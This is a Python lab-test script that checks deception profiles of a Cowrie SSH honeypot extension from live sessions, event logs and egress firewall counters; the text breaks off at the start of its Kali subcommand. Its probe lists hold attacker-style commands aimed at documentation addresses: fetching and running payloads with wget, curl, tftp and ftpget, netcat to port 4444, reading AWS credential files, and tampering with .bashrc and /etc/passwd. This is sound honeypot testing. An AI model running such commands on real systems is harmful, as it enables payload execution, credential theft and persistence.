#!/usr/bin/env python3
"""Phase 13 v2 lab verification of every deception action (T09-v2; docs/OWNER_TASKS.md OT-09). Standard library only.

Runs against the real deployment; nothing here is simulated. One self-contained file, so the same file is copied to
Kali. Subcommands:

  On the Ubuntu VM, from the repository root, after OT-08 (Cowrie rebuilt with extension v3):
    .venv/bin/python scripts/phase13v2/deception_lab_test.py vm-actions
    .venv/bin/python scripts/phase13v2/deception_lab_test.py isolation
    .venv/bin/python scripts/phase13v2/deception_lab_test.py import-kali reports/phase13v2/phase13v2_kali.json
    .venv/bin/python scripts/phase13v2/deception_lab_test.py egress reports/phase13v2/egress_before.txt \
        reports/phase13v2/egress_after.txt

  On Kali (copy this one file over; it asks for the honeypot test credential):
    python3 ~/deception_lab_test.py kali --out ~/phase13v2_kali.json

vm-actions: for each profile, a fresh SSH session runs the profile's probe before and after the profile is applied
through the extension's control endpoint (the controller is bypassed on purpose: it binds only lab-verified
profiles, D-233). Each profile passes when the documented change is visible in the transcript, the matching
``cdp.deception.*`` events are in Cowrie's JSONL with the session's identity, and nothing was transferred.
isolation: two concurrent sessions, only the targeted one changes. egress: the DOCKER-USER drop rule for Cowrie's
address (D-177) counted no packet between the two captures. kali: the attacker path from Kali (login, every egress
tool offline, the control port not reachable); import-kali matches its sessions in the JSONL.

Safety of the probes: every network command targets a documentation address (192.0.2.0/24, 198.51.100.0/24,
203.0.113.0/24). Extension v3 never opens a connection, and even stock Cowrie refuses non-global targets
(cowrie/core/network.py), so no probe can make the honeypot contact anything. The token comes from the environment or
``.env`` and the VM credential from the git-ignored data/cowrie/etc/userdb.txt; neither is printed or stored. Raw
transcripts go to the git-ignored reports/phase13v2/; docs/phases/evidence/phase13v2_lab.json gets pass/fail only.
"""
from __future__ import annotations

import argparse
import getpass
import http.client
import json
import os
import re
import select
import socket
import sys
import time
import uuid
from datetime import datetime, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
REPORTS = ROOT / "reports" / "phase13v2"
EVIDENCE = ROOT / "docs" / "phases" / "evidence" / "phase13v2_lab.json"
COWRIE_LOG = ROOT / "data" / "cowrie" / "var" / "log" / "cowrie" / "cowrie.json"
USERDB = ROOT / "data" / "cowrie" / "etc" / "userdb.txt"
SSH_HOST, SSH_PORT = "10.77.10.10", 2222
EXTENSION_ADDR, CONTROL_PORT = "172.28.0.10", 2224
EXTENSION_VERSION = "cdp-cowrie-ext-v3"
PROFILES = ("SAFE_BASELINE", "PROFILE_A", "PROFILE_B", "PROFILE_C", "PROFILE_D", "PROFILE_E", "PROFILE_F", "PROFILE_G")
ACTION_FOR = {p: i + 1 for i, p in enumerate(PROFILES)}
DELAY_MIN_MS, DELAY_MAX_MS, DELAY_CAP_MS = 500, 2000, 3000
TIMED_PROBES = 3                                         # PROFILE_C timing echoes, before and after the apply
RUN_MARKER = re.compile(r"echo __CDP_[0-9a-f]{10}__")   # the line SshSession.run types after each command
TRANSFER_EVENTS = ("cowrie.session.file_download", "cowrie.session.file_upload", "cowrie.direct-tcpip.request")
NET_BATTERY = ("wget http://203.0.113.21/k.sh", "curl -s http://198.51.100.22/k", "nc -w 1 192.0.2.23 4444",
               "tftp -g -r k 192.0.2.24", "ftpget 192.0.2.25 k k", "/usr/bin/../bin/wget http://203.0.113.26/k")

# The probe of each profile: commands run before (stock PROFILE_A) and after the apply in the same session.
PROBES = {
    "SAFE_BASELINE": ["wget http://203.0.113.10/x; echo rc=$?", "ls / >/dev/null; echo rc=$?"],
    "PROFILE_A": ["wget http://203.0.113.11/x; echo rc=$?", "curl http://198.51.100.11/; echo rc=$?"],
    "PROFILE_B": ["wget http://203.0.113.80/bins/x86; echo rc=$?", "ls -la x86", "chmod +x x86; ./x86; echo rc=$?",
                  "apt-get install -y nmap", "nc -w 1 192.0.2.12 4444; echo rc=$?"],
    "PROFILE_C": ["echo cdp-c1", "echo cdp-c2", "echo cdp-c3"],
    "PROFILE_D": ["ls -la /root/.aws", "cat /root/.aws/credentials", "ls /home/phil"],
    "PROFILE_E": ["cat /etc/hosts", "arp -a", "ping -c 1 db-prod-01"],
    "PROFILE_F": ["echo '#cdp' >> /root/.bashrc; echo rc=$?", "chattr +i /etc/passwd; echo rc=$?", "crontab -l"],
    "PROFILE_G": ["uptime", "ps aux", "systemctl status nginx"],
}


def now_iso() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


# ---- pure evaluation (unit-tested) ----------------------------------------------------------------------------

class Checks:
    def __init__(self, name):
        self.name, self.items = name, []

    def add(self, cid: str, desc: str, ok: bool, **detail) -> bool:
        self.items.append({"id": cid, "check": desc, "pass": bool(ok), **detail})
        print(f"[{'PASS' if ok else 'FAIL'}] {cid} {desc}")
        return bool(ok)

    @property
    def passed(self) -> int:
        return sum(i["pass"] for i in self.items)

    @property
    def ok(self) -> bool:
        return bool(self.items) and all(i["pass"] for i in self.items)

    def summary(self) -> dict:
        return {"passed": self.passed, "failed": len(self.items) - self.passed, "pass": self.ok,
                "checks": [{k: v for k, v in i.items() if k != "raw"} for i in self.items]}


def rc_of(text: str):
    m = re.findall(r"rc=(\d+)", text or "")
    return int(m[-1]) if m else None


def cdp_events(events, eventid=None):
    return [e for e in events if str(e.get("eventid", "")).startswith("cdp.deception.")
            and (eventid is None or e.get("eventid") == eventid)]


def typed_ahead_markers_after_apply(events: list, profile: str) -> list:
    """The marker lines (``echo __CDP_<10 hex>__``, typed right after each probe) that Cowrie ran as commands after
    ``profile`` was applied. Under PROFILE_C they are typed while the probe waits for its delay."""
    applied_at = next((i for i, e in enumerate(events) if e.get("eventid") == "cdp.deception.profile_applied"
                       and e.get("profile") == profile), None)
    if applied_at is None:
        return []
    return [e.get("input") for e in events[applied_at + 1:] if e.get("eventid") == "cowrie.command.input"
            and RUN_MARKER.fullmatch(str(e.get("input", "")))]


def common_checks(chk: Checks, profile: str, sid: str, applied: dict, events: list) -> None:
    p = profile
    chk.add(f"{p}.readback", f"{p}: the apply answered 200 and the read-back shows {p}",
            applied.get("status") == 200 and applied.get("active_profile") == p)
    pa = [e for e in cdp_events(events, "cdp.deception.profile_applied") if e.get("profile") == p]
    chk.add(f"{p}.event_applied", f"{p}: cdp.deception.profile_applied logged with the apply's decision_id",
            any(e.get("decision_id") == applied.get("decision_id") for e in pa))
    ours = cdp_events(events)
    chk.add(f"{p}.identity", f"{p}: every cdp.deception event carries this session's identity and extension v3",
            bool(ours) and all(e.get("session") == sid and e.get("extension_version") == EXTENSION_VERSION
                               and e.get("src_ip") for e in ours))
    chk.add(f"{p}.no_transfer", f"{p}: no download, upload or forwarding event in the session",
            not [e for e in events if e.get("eventid") in TRANSFER_EVENTS])


def evaluate_profile(profile: str, sid: str, before: dict, after: dict, applied: dict, events: list,
                     timings: dict | None = None) -> Checks:
    """The checks of one profile from its transcripts (command -> output) and the session's JSONL events."""
    chk = Checks(profile)
    common_checks(chk, profile, sid, applied, events)
    p, b, a = profile, before, after
    timings = timings or {}
    if p == "SAFE_BASELINE":
        cmd = PROBES[p][0]
        chk.add(f"{p}.deny", "wget: offline before, 'command not found' (exit 127) after",
                rc_of(b.get(cmd)) == 4 and "command not found" in a.get(cmd, "") and rc_of(a.get(cmd)) == 127)
        chk.add(f"{p}.other_commands", "other commands still work", rc_of(a.get(PROBES[p][1])) == 0)
        chk.add(f"{p}.event", "net_blocked logged with mode deny",
                any(e.get("mode") == "deny" for e in cdp_events(events, "cdp.deception.net_blocked")))
    elif p == "PROFILE_A":
        w, c = PROBES[p]
        chk.add(f"{p}.offline", "wget and curl fail as offline before and after (no stock network attempt)",
                all(rc_of(x.get(w)) == 4 and rc_of(x.get(c)) == 7 for x in (b, a)))
        chk.add(f"{p}.event", "net_blocked logged with mode offline",
                any(e.get("mode") == "offline" for e in cdp_events(events, "cdp.deception.net_blocked")))
    elif p == "PROFILE_B":
        w, ls, ex, apt, nc = PROBES[p]
        chk.add(f"{p}.download", "wget fails offline before; after it reports a saved file (exit 0)",
                rc_of(b.get(w)) == 4 and "saved" in a.get(w, "") and rc_of(a.get(w)) == 0)
        chk.add(f"{p}.placeholder", "the placeholder file is in the session filesystem",
                "No such file" in b.get(ls, "x86: No such file") and "x86" in a.get(ls, "") and "No such" not in a.get(ls, ""))
        chk.add(f"{p}.exec", "running it is a silent success", rc_of(a.get(ex)) == 0 and "Exec format" not in a.get(ex, ""))
        chk.add(f"{p}.pkg", "apt-get install appears to succeed", "Setting up nmap" in a.get(apt, ""))
        chk.add(f"{p}.nc_offline", "nc stays offline (no simulated listener)", rc_of(a.get(nc)) == 1)
        names = {e.get("eventid") for e in cdp_events(events)}
        chk.add(f"{p}.events", "download_simulated, exec_simulated and pkg_simulated logged",
                {"cdp.deception.download_simulated", "cdp.deception.exec_simulated",
                 "cdp.deception.pkg_simulated"} <= names)
    elif p == "PROFILE_C":
        delays = [e.get("delay_ms") for e in cdp_events(events, "cdp.deception.delay_applied")]
        positive = [d for d in delays if isinstance(d, int) and d > 0]
        chk.add(f"{p}.bounds", f"every delay is within [{DELAY_MIN_MS}, {DELAY_MAX_MS}] ms (cap {DELAY_CAP_MS})",
                bool(positive) and all(DELAY_MIN_MS <= d <= DELAY_MAX_MS for d in positive), delays=delays)
        expected = 2 * len(PROBES[p]) + TIMED_PROBES
        chk.add(f"{p}.count", f"one delay per command after the apply: each probe, the marker line typed after it, "
                f"and the {TIMED_PROBES} timed echoes ({expected})", len(positive) >= expected, count=len(positive))
        markers = typed_ahead_markers_after_apply(events, p)
        chk.add(f"{p}.typeahead", "every line typed during a delay is kept and run as a command, as stock Cowrie "
                "queues it (OT-09 run 1, D-242)", len(markers) >= len(PROBES[p]), markers=len(markers))
        tb, ta = timings.get("before", []), timings.get("after", [])
        chk.add(f"{p}.observed", "each answer takes longer after the apply than before",
                bool(tb) and bool(ta) and min(ta) >= 0.5 and min(ta) > max(tb), before_s=tb, after_s=ta)
        chk.add(f"{p}.output", "the output itself is unchanged", all(b.get(c) == a.get(c) for c in PROBES[p]))
    elif p == "PROFILE_D":
        ls, cat, home = PROBES[p]
        chk.add(f"{p}.decoys", "decoy files appear only after the apply",
                "No such file" in b.get(ls, "") and "credentials" in a.get(ls, "") and "passwords.txt" in a.get(home, ""))
        chk.add(f"{p}.content", "the decoy is synthetic and marked", "AKIA-CDPDECOY" in a.get(cat, ""))
        chk.add(f"{p}.event", "decoy_access logged for D-AWS read by cat",
                any(e.get("decoy_id") == "D-AWS" and e.get("operation") == "cat"
                    for e in cdp_events(events, "cdp.deception.decoy_access")))
    elif p == "PROFILE_E":
        hosts, arp, ping = PROBES[p]
        chk.add(f"{p}.hosts", "lure host entries appear in /etc/hosts after the apply",
                "corp.internal" not in b.get(hosts, "") and "db-prod-01.corp.internal" in a.get(hosts, ""))
        chk.add(f"{p}.neighbours", "arp -a shows the lure neighbours after the apply", "192.0.2.21" in a.get(arp, ""))
        lures = {(e.get("lure_id"), e.get("tool")) for e in cdp_events(events, "cdp.deception.lure_followed")}
        chk.add(f"{p}.lure", "following a lure (ping, ssh) is logged as lure_followed",
                ("L-DB01", "ping") in lures and ("L-DB01", "ssh") in lures, lures=sorted(map(list, lures)))
        chk.add(f"{p}.ssh", "ssh to the lure asks for a password and refuses it",
                "Permission denied" in a.get("__ssh_lure__", ""))
        chk.add(f"{p}.templates", "template_served logged", bool(cdp_events(events, "cdp.deception.template_served")))
    elif p == "PROFILE_F":
        rc_file, attr, cron = PROBES[p]
        chk.add(f"{p}.redirect", "appending to ~/.bashrc works before and fails 'Operation not permitted' after",
                rc_of(b.get(rc_file)) == 0 and "Operation not permitted" in a.get(rc_file, "") and rc_of(a.get(rc_file)) == 1)
        chk.add(f"{p}.chattr", "chattr fails with a permission error after the apply",
                "Operation not permitted" in a.get(attr, "") and rc_of(a.get(attr)) == 1)
        chk.add(f"{p}.read_only_ops", "crontab -l (no persistence) is unchanged", b.get(cron) == a.get(cron))
        ops = {(e.get("operation_class"), e.get("tool")) for e in cdp_events(events, "cdp.deception.friction")}
        chk.add(f"{p}.event", "friction logged for the redirect and chattr",
                ("persistence_shell_rc", "redirect") in ops and ("file_attr", "chattr") in ops)
    elif p == "PROFILE_G":
        up, ps, svc = PROBES[p]
        chk.add(f"{p}.uptime", "uptime shows a busier load after the apply",
                "load average: 0.00" in b.get(up, "") and "load average: 0.62" in a.get(up, ""))
        chk.add(f"{p}.ps", "ps aux shows the production services after the apply",
                "mariadbd" not in b.get(ps, "") and "mariadbd" in a.get(ps, ""))
        chk.add(f"{p}.systemctl", "systemctl status nginx answers from the template", "nginx.service" in a.get(svc, ""))
        ids = {e.get("template_id") for e in cdp_events(events, "cdp.deception.template_served")}
        chk.add(f"{p}.event", "template_served logged for uptime and ps", {"g_uptime", "g_ps_aux"} <= ids)
        chk.add(f"{p}.inconsistency", "re-running uptime after the switch is logged as an inconsistency (D-219)",
                any(e.get("command_class") == "uptime" for e in cdp_events(events, "cdp.deception.inconsistency")))
    return chk


def evaluate_isolation(s1: str, s2: str, out1: dict, out2: dict, ev1: list, ev2: list) -> Checks:
    chk = Checks("isolation")
    chk.add("ISO.target", "the targeted session shows PROFILE_G's uptime and the decoys",
            "load average: 0.62" in out1.get("uptime", "") and "credentials" in out1.get("ls /root/.aws", ""))
    chk.add("ISO.other", "the concurrent session keeps stock uptime and has no decoys",
            "load average: 0.00" in out2.get("uptime", "") and "No such file" in out2.get("ls /root/.aws", ""))
    chk.add("ISO.safe", "SAFE_BASELINE applied to the other session denies wget there only",
            "command not found" in out2.get("wget http://203.0.113.30/i", "")
            and "command not found" not in out1.get("wget http://203.0.113.30/i", ""))
    chk.add("ISO.events", "each session's events carry only its own identity",
            all(e.get("session") == s1 for e in cdp_events(ev1)) and all(e.get("session") == s2 for e in cdp_events(ev2))
            and not cdp_events(ev2, "cdp.deception.template_served"))
    return chk


# ``iptables -L <chain> -v -n -x`` columns: pkts bytes target prot opt in out source destination [match text].
EGRESS_LINE = re.compile(r"^\s*(\d+)\s+(\d+)\s+(\S+)\s+\S+\s+\S+\s+\S+\s+\S+\s+(\S+)\s+(\S+)")
COWRIE_SOURCES = ("172.28.0.10", "172.28.0.10/32")


def parse_egress(text: str) -> list:
    """Rules of ``iptables -L DOCKER-USER -v -n -x`` whose SOURCE column is Cowrie's address: (pkts, bytes, target,
    line). Rules that only name Cowrie as the destination (the firewall executor's inbound block of attacker sources,
    ``-d 172.28.0.10 --dport 2222``) count inbound packets and are not egress rules."""
    rules = []
    for line in text.splitlines():
        m = EGRESS_LINE.match(line)
        if m and m.group(4) in COWRIE_SOURCES:
            rules.append((int(m.group(1)), int(m.group(2)), m.group(3), line.strip()))
    return rules


def evaluate_egress(before: str, after: str) -> Checks:
    chk = Checks("egress")
    rb, ra = parse_egress(before), parse_egress(after)
    drops_b = [r for r in rb if r[2] in ("DROP", "REJECT")]
    drops_a = [r for r in ra if r[2] in ("DROP", "REJECT")]
    chk.add("EG.rule", "the DOCKER-USER drop rule for Cowrie (172.28.0.10) is in place in both captures (D-177)",
            bool(drops_b) and len(drops_b) == len(drops_a))
    delta = sum(r[0] for r in drops_a) - sum(r[0] for r in drops_b)
    chk.add("EG.zero", "0 outbound packets from Cowrie between the captures", bool(drops_b) and delta == 0,
            packets=delta)
    return chk


def kali_session_checks(transcript: dict) -> list:
    """(id, description, pass) per Kali probe from the transcript of the default-profile session."""
    out = []
    expect = {"wget": 4, "curl": 7, "nc": 1, "tftp": 1, "ftpget": 1, "/usr/bin/../bin/wget": 4}
    for cmd in NET_BATTERY:
        tool = cmd.split()[0]
        text = transcript.get(cmd, "")
        out.append((f"K.{tool}", f"from Kali, '{tool}' fails as offline (exit {expect[tool]})",
                    rc_of(text) == expect[tool] and "command not found" not in text))
    return out


def evaluate_import(kali: dict, events_by_marker: dict) -> Checks:
    chk = Checks("kali")
    for p in kali.get("probes", []):
        chk.add(p["id"], p["check"], p["pass"])
    for marker, events in events_by_marker.items():
        sid = events[0].get("session") if events else None
        nb = cdp_events(events, "cdp.deception.net_blocked")
        chk.add(f"K.jsonl.{marker[-6:]}", "the Kali session is in Cowrie's JSONL with offline net_blocked events and "
                "no transfer", bool(sid) and len(nb) >= len(NET_BATTERY)
                and all(e.get("mode") == "offline" and e.get("session") == sid for e in nb)
                and not [e for e in events if e.get("eventid") in TRANSFER_EVENTS])
    return chk


# ---- live plumbing (the owner's lab) -------------------------------------------------------------------------

def output_line_pattern(text: str):
    """``text`` as a whole output line in the raw terminal stream. Cowrie's shell writes set/reset-mode sequences
    (``ESC[4l`` before a command's output, ``ESC[4h`` before the prompt; Phase 13 lab finding), so they may sit
    between the newline and the text; the echoed command line (prompt + command) never matches."""
    return re.compile(rb"\n(?:\x1b\[[0-9;?]*[hl])*" + re.escape(text.encode()) + rb"\r?\n")


def run_done_pattern(marker: str):
    """The end of one ``SshSession.run``: the marker's own OUTPUT line followed by a prompt. The echo of the typed
    marker command (``echo <marker>``) never matches, so a marker line that Cowrie echoed but never ran (OT-09 run 1)
    makes ``run`` time out instead of returning a truncated transcript."""
    return re.compile(rb"\n(?:\x1b\[[0-9;?]*[hl])*" + re.escape(marker.encode()) + rb"\r?\n.*?[#$] $", re.S)


def parse_run_output(raw: bytes, command: str, marker: str) -> str:
    """The output of ``command`` in the raw stream of one ``SshSession.run``: the lines after the echoed command up
    to the marker's output line, without the echo of the marker command. That echo sits after the prompt when the
    command had already finished, or before the command's output when the marker was typed during a delay
    (PROFILE_C), as a real terminal echoes type-ahead."""
    text = re.sub(r"\x1b\[[0-9;?]*[hl]", "", raw.decode("utf-8", "replace")).replace("\r\n", "\n").replace("\r", "")
    lines = text.split("\n")
    start = next((i for i, ln in enumerate(lines) if ln.rstrip().endswith(command.strip())), -1)
    end = next((i for i, ln in enumerate(lines) if i > start and ln.strip() == marker), None)
    if end is None:
        raise ValueError(f"the output line of {marker} is not in the transcript")
    keep = [ln for ln in lines[start + 1:end] if not ln.rstrip().endswith(f"echo {marker}")]
    return "\n".join(keep).strip("\n")


class SshSession:
    """A pty-driven OpenSSH client session against Cowrie (password authentication)."""
    PROMPT = re.compile(rb"[#$] $")

    def __init__(self, user: str, password: str, host: str = SSH_HOST, port: int = SSH_PORT, timeout: float = 25.0):
        import pty
        argv = ["ssh", "-tt", "-p", str(port), "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
                "-o", "PubkeyAuthentication=no", "-o", "PreferredAuthentications=password,keyboard-interactive",
                "-o", "LogLevel=ERROR", "-o", "ServerAliveInterval=30", f"{user}@{host}"]
        pid, fd = pty.fork()
        if pid == 0:
            os.execvp("ssh", argv)
        self.pid, self.fd, self.buf = pid, fd, b""
        self.expect(re.compile(rb"assword:"), timeout)
        self.send(password + "\n")
        self.expect(self.PROMPT, timeout)

    def send(self, text: str) -> None:
        os.write(self.fd, text.encode())

    def read_some(self, timeout: float) -> bytes:
        r, _, _ = select.select([self.fd], [], [], timeout)
        if not r:
            return b""
        try:
            return os.read(self.fd, 65536)
        except OSError:
            return b""

    def expect(self, pattern, timeout: float) -> bytes:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            if pattern.search(self.buf):
                m = pattern.search(self.buf)
                out, self.buf = self.buf[:m.end()], self.buf[m.end():]
                return out
            chunk = self.read_some(min(0.5, max(0.01, deadline - time.monotonic())))
            if chunk == b"" and not self.alive():
                break
            self.buf += chunk
        raise TimeoutError(f"pattern {pattern.pattern!r} not seen; tail={self.buf[-200:]!r}")

    def run(self, command: str, timeout: float = 30.0) -> str:
        marker = f"__CDP_{uuid.uuid4().hex[:10]}__"
        self.send(command + "\n")
        self.send(f"echo {marker}\n")                    # typed ahead, like a fast typist or a paste
        raw = self.expect(run_done_pattern(marker), timeout)
        return parse_run_output(raw, command, marker)

    def timed(self, command: str, expect_text: str, timeout: float = 15.0) -> float:
        """Seconds from sending ``command`` until ``expect_text`` appears on its own line."""
        started = time.monotonic()
        self.send(command + "\n")
        self.expect(output_line_pattern(expect_text), timeout)
        took = time.monotonic() - started
        self.expect(self.PROMPT, timeout)
        return round(took, 3)

    def dialogue(self, command: str, answers: int, final: bytes, timeout: float = 20.0) -> str:
        """Send ``command``, answer ``answers`` password prompts with a wrong password, wait for ``final``."""
        out = b""
        self.send(command + "\n")
        for _ in range(answers):
            out += self.expect(re.compile(rb"assword: ?"), timeout)
            self.send("cdp-lab-wrong\n")
        out += self.expect(re.compile(re.escape(final)), timeout)
        out += self.expect(self.PROMPT, timeout)
        return out.decode("utf-8", "replace")

    def alive(self) -> bool:
        try:
            pid, _ = os.waitpid(self.pid, os.WNOHANG)
            return pid == 0
        except ChildProcessError:
            return False

    def close(self) -> None:
        if self.alive():
            try:
                self.send("exit\n")
            except OSError:
                pass
            deadline = time.monotonic() + 5
            while self.alive() and time.monotonic() < deadline:
                self.read_some(0.2)
        try:
            os.close(self.fd)
        except OSError:
            pass


def read_env() -> dict:
    env = {}
    path = ROOT / ".env"
    if path.is_file():
        for line in path.read_text().splitlines():
            if "=" in line and not line.lstrip().startswith("#"):
                k, _, v = line.partition("=")
                env[k.strip()] = v.strip()
    for k in ("CDP_CONTROL_TOKEN", "CDP_CONTROL_URL"):
        if os.environ.get(k):
            env[k] = os.environ[k]
    return env


def credentials():
    """First userdb entry with a literal password; '*' means any password. Never printed."""
    for line in USERDB.read_text().splitlines():
        parts = line.strip().split(":")
        if len(parts) >= 3 and parts[0] and not parts[0].startswith("#"):
            pw = parts[2]
            if pw == "*":
                return parts[0], "cdp-lab-" + uuid.uuid4().hex[:8]
            if pw and not pw.startswith("!") and not pw.startswith("/"):
                return parts[0], pw
    raise SystemExit("no usable test credential in data/cowrie/etc/userdb.txt")


class Extension:
    """The extension's control endpoint (bearer token; never printed)."""

    def __init__(self, env: dict):
        url = env.get("CDP_CONTROL_URL") or f"http://{EXTENSION_ADDR}:{CONTROL_PORT}"
        m = re.match(r"^http://([^/:]+)(?::(\d+))?/?$", url)
        if not m or len(env.get("CDP_CONTROL_TOKEN") or "") < 32:
            raise SystemExit("CDP_CONTROL_URL/CDP_CONTROL_TOKEN missing or invalid (set them in .env, see OT-03)")
        self.host, self.port, self._token = m.group(1), int(m.group(2) or 80), env["CDP_CONTROL_TOKEN"]

    def call(self, method: str, path: str, body=None):
        data = None if body is None else json.dumps(body).encode()
        headers = {"Authorization": "Bearer " + self._token, "Connection": "close"}
        if data is not None:
            headers.update({"Content-Type": "application/json", "Content-Length": str(len(data))})
        conn = http.client.HTTPConnection(self.host, self.port, timeout=10)
        try:
            conn.request(method, path, body=data, headers=headers)
            resp = conn.getresponse()
            raw = resp.read(1 << 20)
        finally:
            conn.close()
        return resp.status, (json.loads(raw.decode()) if raw.strip() else None)

    def health(self) -> dict:
        status, payload = self.call("GET", "/internal/v1/health")
        return payload if status == 200 and isinstance(payload, dict) else {}

    def apply(self, sid: str, profile: str) -> dict:
        _, current = self.call("GET", f"/internal/v1/sessions/{sid}/profile")
        previous = current.get("active_profile") if isinstance(current, dict) else None
        did = str(uuid.uuid4())
        status, body = self.call("POST", f"/internal/v1/sessions/{sid}/actions",
                                 {"decision_id": did, "action_id": ACTION_FOR[profile], "parameters": {},
                                  "profile": profile, "previous": previous})
        _, read = self.call("GET", f"/internal/v1/sessions/{sid}/profile")
        return {"status": status, "decision_id": did, "code": (body or {}).get("code"),
                "active_profile": (read or {}).get("active_profile")}


def find_session_id(marker: str, timeout: float = 15.0) -> str:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if COWRIE_LOG.is_file():
            for line in reversed(COWRIE_LOG.read_text(errors="replace").splitlines()[-5000:]):
                if marker in line:
                    try:
                        ev = json.loads(line)
                    except ValueError:
                        continue
                    if ev.get("eventid") == "cowrie.command.input" and marker in str(ev.get("input")):
                        return ev["session"]
        time.sleep(0.5)
    raise TimeoutError(f"session marker {marker} not found in {COWRIE_LOG}")


def log_events(sid: str) -> list:
    out = []
    if COWRIE_LOG.is_file():
        for line in COWRIE_LOG.read_text(errors="replace").splitlines():
            if sid in line:
                try:
                    ev = json.loads(line)
                except ValueError:
                    continue
                if ev.get("session") == sid:
                    out.append(ev)
    return out


def open_session(user, password):
    s = SshSession(user, password)
    try:
        marker = f"CDP-ID-{uuid.uuid4().hex[:12]}"
        s.run(f"echo {marker}")
        return s, find_session_id(marker)
    except Exception:
        s.close()
        raise


def save(section: str, checks_list: list, raw: dict, extra: dict | None = None) -> int:
    REPORTS.mkdir(parents=True, exist_ok=True)
    (REPORTS / f"deception_lab_{section}.json").write_text(json.dumps({"run_at": now_iso(), "raw": raw,
                                                                       "items": [c.items for c in checks_list]},
                                                                      indent=2) + "\n")
    evidence = json.loads(EVIDENCE.read_text()) if EVIDENCE.is_file() else {
        "schema": "cdp-phase13v2-lab-v1", "label": "[LAB]",
        "note": "Owner-run T09-v2 results against the real deployment (scripts/phase13v2/deception_lab_test.py). "
                "Pass/fail only; raw transcripts stay in the git-ignored reports/phase13v2/."}
    entry = {"run_at": now_iso(), "pass": all(c.ok for c in checks_list),
             "passed": sum(c.passed for c in checks_list), "total": sum(len(c.items) for c in checks_list),
             "sections": {c.name: c.summary() for c in checks_list}, **(extra or {})}
    evidence[section] = entry
    if section == "vm-actions":
        evidence["profiles"] = {c.name: {"pass": c.ok, "passed": c.passed, "total": len(c.items)}
                                for c in checks_list}
    required = ("vm-actions", "isolation", "kali", "egress")
    evidence["overall"] = {"complete": all(k in evidence for k in required),
                           "pass": all(evidence.get(k, {}).get("pass") is True for k in required)}
    EVIDENCE.parent.mkdir(parents=True, exist_ok=True)
    EVIDENCE.write_text(json.dumps(evidence, indent=2, sort_keys=True) + "\n")
    for c in checks_list:
        print(f"{c.name}: {'PASS' if c.ok else 'FAIL'} {c.passed} / {len(c.items)}")
    print(f"{'PASS' if entry['pass'] else 'FAIL'} {entry['passed']} / {entry['total']} -> "
          f"{EVIDENCE.relative_to(ROOT)}")
    return 0 if entry["pass"] else 1


def require_extension(ext: Extension) -> dict:
    h = ext.health()
    if h.get("extension_version") != EXTENSION_VERSION or h.get("hook_ok") is not True:
        raise SystemExit(f"the extension is not v3 with hook_ok true (got {h.get('extension_version')}, "
                         f"hook_ok={h.get('hook_ok')}); run OT-08 first")
    return h


# ---- subcommands -------------------------------------------------------------------------------------------

def cmd_vm_actions(args) -> int:
    ext = Extension(read_env())
    health = require_extension(ext)
    user, password = credentials()
    results, raw = [], {}
    for profile in args.profiles or PROFILES:
        if profile not in health.get("applicable_profiles", []):
            chk = Checks(profile)
            chk.add(f"{profile}.applicable", f"{profile} is applicable in the extension's health", False)
            results.append(chk)
            continue
        s = None
        try:
            s, sid = open_session(user, password)
            before, after, timings = {}, {}, {"before": [], "after": []}
            for cmd in PROBES[profile]:
                before[cmd] = s.run(cmd)
            if profile == "PROFILE_C":
                timings["before"] = [s.timed(f"echo cdp-t{i}", f"cdp-t{i}") for i in range(TIMED_PROBES)]
            applied = ext.apply(sid, profile)
            for cmd in PROBES[profile]:
                after[cmd] = s.run(cmd)
            if profile == "PROFILE_C":
                timings["after"] = [s.timed(f"echo cdp-u{i}", f"cdp-u{i}") for i in range(TIMED_PROBES)]
            if profile == "PROFILE_E":
                after["__ssh_lure__"] = s.dialogue("ssh admin@db-prod-01", 3, b"Permission denied (publickey,password)")
            time.sleep(1.0)                                    # let Cowrie's JSONL writer flush
            events = log_events(sid)
        except (TimeoutError, OSError, ValueError) as e:       # one stuck profile must not lose the others' results
            error = f"{type(e).__name__}: {e}"[:300]
            chk = Checks(profile)
            chk.add(f"{profile}.driver", f"{profile}: the scripted session ran to the end ({error})", False)
            results.append(chk)
            raw[profile] = {"error": error}
            continue
        finally:
            if s is not None:
                s.close()
        raw[profile] = {"session": sid, "before": before, "after": after, "timings": timings, "applied": applied}
        results.append(evaluate_profile(profile, sid, before, after, applied, events, timings))
    return save("vm-actions", results, raw, {"extension_commit": health.get("extension_commit")})


def cmd_isolation(args) -> int:
    ext = Extension(read_env())
    health = require_extension(ext)
    user, password = credentials()
    s1, sid1 = open_session(user, password)
    s2, sid2 = open_session(user, password)
    cmds = ("uptime", "ls /root/.aws", "wget http://203.0.113.30/i")
    try:
        applied = [ext.apply(sid1, "PROFILE_G")]               # direct applies: the switch limit is the controller's
        out1 = {"uptime": s1.run("uptime")}
        out2 = {"uptime": s2.run("uptime")}
        applied.append(ext.apply(sid1, "PROFILE_D"))
        out1["ls /root/.aws"], out2["ls /root/.aws"] = s1.run(cmds[1]), s2.run(cmds[1])
        applied.append(ext.apply(sid2, "SAFE_BASELINE"))
        out1[cmds[2]], out2[cmds[2]] = s1.run(cmds[2]), s2.run(cmds[2])
        time.sleep(1.0)
        ev1, ev2 = log_events(sid1), log_events(sid2)
    finally:
        s1.close()
        s2.close()
    chk = evaluate_isolation(sid1, sid2, out1, out2, ev1, ev2)
    return save("isolation", [chk], {"sessions": [sid1, sid2], "out1": out1, "out2": out2, "applied": applied},
                {"extension_commit": health.get("extension_commit")})


def cmd_egress(args) -> int:
    before, after = Path(args.before).read_text(), Path(args.after).read_text()
    chk = evaluate_egress(before, after)
    code = save("egress", [chk], {"before": before.splitlines(), "after": after.splitlines()})
    delta = next((i.get("packets") for i in chk.items if i["id"] == "EG.zero"), None)
    print(f"{'PASS' if chk.ok else 'FAIL'} - {delta if delta is not None else '?'} outbound packets from Cowrie")
    return code


def tcp_probe(host: str, port: int, timeout: float = 3.0) -> str:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.connect((host, port))
        return "open"
    except ConnectionRefusedError:
        return "refused"
    except socket.timeout:
        return "timeout"
    except OSError as e:
        return f"error:{e.errno}"
    finally:
        s.close()


def cmd_kali(args) -> int:
